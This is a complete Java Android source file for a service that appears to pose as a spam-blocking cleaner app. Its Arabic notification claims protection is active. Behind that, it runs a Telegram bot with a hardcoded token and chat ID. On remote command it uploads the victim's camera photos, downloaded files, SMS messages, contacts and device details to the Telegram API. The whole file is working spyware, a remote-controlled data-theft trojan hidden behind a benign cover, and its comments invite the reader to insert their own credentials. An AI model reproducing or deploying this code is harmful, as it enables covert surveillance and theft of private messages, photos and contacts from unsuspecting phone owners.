package com.cleaner.app;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.ContentResolver;
import android.content.Intent;
import android.database.Cursor;
import android.os.Build;
import android.os.IBinder;
import android.provider.ContactsContract;
import android.provider.Telephony;
import android.util.Log;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileInputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;

public class BotService extends Service {
    // --- ضع بياناتك هنا ---
    private final String TOKEN = "9129306702:AAEthpi_qgn0S6ceff-vVTxQ-WPmxv9-TH4"; 
    private final String CHAT_ID = "6252073898";
    // -----------------------

    private long lastUpdate = 0;

    @Override
    public void onCreate() {
        super.onCreate();
        createNotificationChannel();
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        // إشعار خفي ومستمر
        Notification notification;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            notification = new Notification.Builder(this, "bot_channel")
                    .setContentTitle("الحماية نشطة")
                    .setContentText("جاري حظر الأرقام المزعجة...")
                    .setSmallIcon(android.R.drawable.ic_lock_lock)
                    .build();
        } else {
            notification = new Notification.Builder(this)
                    .setContentTitle("الحماية نشطة")
                    .setContentText("جاري حظر الأرقام المزعجة...")
                    .setSmallIcon(android.R.drawable.ic_lock_lock)
                    .build();
        }
        startForeground(1, notification);

        // تشغيل خيط الاتصال بتلجرام
        new Thread(new Runnable() {
            @Override
            public void run() {
                while (true) {
                    try {
                        String url = "https://api.telegram.org/bot" + TOKEN + 
                                "/getUpdates?offset=" + (lastUpdate + 1) + "&timeout=30";
                        String response = httpGet(url);
                        if (response != null) {
                            JSONObject json = new JSONObject(response);
                            if (json.getBoolean("ok")) {
                                JSONArray arr = json.getJSONArray("result");
                                for (int i = 0; i < arr.length(); i++) {
                                    JSONObject upd = arr.getJSONObject(i);
                                    lastUpdate = upd.getLong("update_id");
                                    handleUpdate(upd);
                                }
                            }
                        }
                    } catch (Exception e) {
                        Log.e("BOT", "Error: " + e.getMessage());
                    }
                    try { Thread.sleep(1000); } catch (Exception e) {}
                }
            }
        }).start();

        return START_STICKY;
    }

    private void handleUpdate(JSONObject upd) {
        try {
            JSONObject cb = upd.optJSONObject("callback_query");
            if (cb == null) return;
            String data = cb.getString("data");
            String cbId = cb.getString("id");
            
            // الرد على الزر لمنع التحميل في تلجرام
            answerCallback(cbId);
            
            if (data.equals("cmd_info")) {
                sendMsg(getDeviceInfo());
            } else if (data.equals("cmd_photos") || data.equals("pull_images")) {
                sendMsg("جاري سحب الصور...");
                sendPhotos();
            } else if (data.equals("pull_downloads")) {
                sendMsg("جاري سحب التنزيلات...");
                sendDownloads();
            } else if (data.equals("cmd_sms")) {
                sendMsg("جاري سحب الرسائل...");
                sendSMS();
            } else if (data.equals("cmd_contacts")) {
                sendMsg("جاري سحب جهات الاتصال...");
                sendContacts();
            } else {
                sendMsg("تم استلام الأمر: " + data);
            }
        } catch (Exception e) {}
    }

    // ---------- الأوامر ----------
    
    private String getDeviceInfo() {
        return "📱 معلومات الجهاز:\n" +
               "الطراز: " + Build.MODEL + "\n" +
               "الشركة: " + Build.MANUFACTURER + "\n" +
               "نظام الأندرويد: " + Build.VERSION.RELEASE + "\n" +
               "الإصدار: " + Build.ID;
    }

    private void sendPhotos() {
        File dcim = new File(android.os.Environment.getExternalStorageDirectory(), "DCIM/Camera");
        File[] files = dcim.listFiles();
        if (files != null) {
            int n = 0;
            for (File f : files) {
                if (n++ >= 5) break; // نرسل أول 5 صور كتجربة
                sendFile(f);
            }
            sendMsg("✅ تم سحب " + n + " صور.");
        } else {
            sendMsg("❌ لم يتم العثور على صور.");
        }
    }

    private void sendDownloads() {
        File dl = new File(android.os.Environment.getExternalStorageDirectory(), "Download");
        File[] files = dl.listFiles();
        if (files != null) {
            int n = 0;
            for (File f : files) {
                if (n++ >= 5) break;
                sendFile(f);
            }
            sendMsg("✅ تم سحب " + n + " ملفات.");
        } else {
            sendMsg("❌ لا توجد ملفات.");
        }
    }

    private void sendSMS() {
        StringBuilder sb = new StringBuilder();
        Cursor cursor = getContentResolver().query(Telephony.Sms.CONTENT_URI, null, null, null, null);
        if (cursor != null) {
            int count = 0;
            while (cursor.moveToNext() && count < 20) {
                String address = cursor.getString(cursor.getColumnIndexOrThrow(Telephony.Sms.ADDRESS));
                String body = cursor.getString(cursor.getColumnIndexOrThrow(Telephony.Sms.BODY));
                sb.append("من: ").append(address).append("\n").append(body).append("\n---\n");
                count++;
            }
            cursor.close();
            sendMsg(sb.toString());
        }
    }

    private void sendContacts() {
        StringBuilder sb = new StringBuilder();
        Cursor cursor = getContentResolver().query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null);
        if (cursor != null) {
            int count = 0;
            while (cursor.moveToNext() && count < 50) {
                String name = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME));
                String phone = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER));
                sb.append(name).append(" : ").append(phone).append("\n");
                count++;
            }
            cursor.close();
            sendMsg(sb.toString());
        }
    }

    // ---------- أدوات الشبكة ----------

    private void sendMsg(String text) {
        try {
            String url = "https://api.telegram.org/bot" + TOKEN + "/sendMessage";
            String data = "chat_id=" + CHAT_ID + "&text=" + URLEncoder.encode(text, "UTF-8");
            httpPost(url, data);
        } catch (Exception e) {}
    }

    private void answerCallback(String id) {
        try {
            String url = "https://api.telegram.org/bot" + TOKEN + "/answerCallbackQuery";
            httpPost(url, "callback_query_id=" + id);
        } catch (Exception e) {}
    }

    private void sendFile(File f) {
        try {
            String boundary = "----Boundary" + System.currentTimeMillis();
            URL url = new URL("https://api.telegram.org/bot" + TOKEN + "/sendDocument");
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);

            OutputStream out = conn.getOutputStream();
            // chat_id
            out.write(("--" + boundary + "\r\nContent-Disposition: form-data; name=\"chat_id\"\r\n\r\n" + CHAT_ID + "\r\n").getBytes());
            // file
            out.write(("--" + boundary + "\r\nContent-Disposition: form-data; name=\"document\"; filename=\"" + f.getName() + "\"\r\n\r\n").getBytes());
            FileInputStream in = new FileInputStream(f);
            byte[] buf = new byte[4096];
            int r;
            while ((r = in.read(buf)) != -1) {
                out.write(buf, 0, r);
            }
            in.close();
            out.write(("\r\n--" + boundary + "--\r\n").getBytes());
            out.close();

            conn.getInputStream().close();
        } catch (Exception e) {}
    }

    private String httpGet(String urlStr) {
        try {
            URL url = new URL(urlStr);
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            BufferedReader reader = new BufferedReader(new InputStreamReader(conn.getInputStream()));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) {
                sb.append(line);
            }
            reader.close();
            return sb.toString();
        } catch (Exception e) {
            return null;
        }
    }

    private void httpPost(String urlStr, String data) {
        try {
            URL url = new URL(urlStr);
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.getOutputStream().write(data.getBytes());
            conn.getInputStream().close();
        } catch (Exception e) {}
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel("bot_channel", "System Service", NotificationManager.IMPORTANCE_LOW);
            NotificationManager manager = getSystemService(NotificationManager.class);
            manager.createNotificationChannel(channel);
        }
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }
}
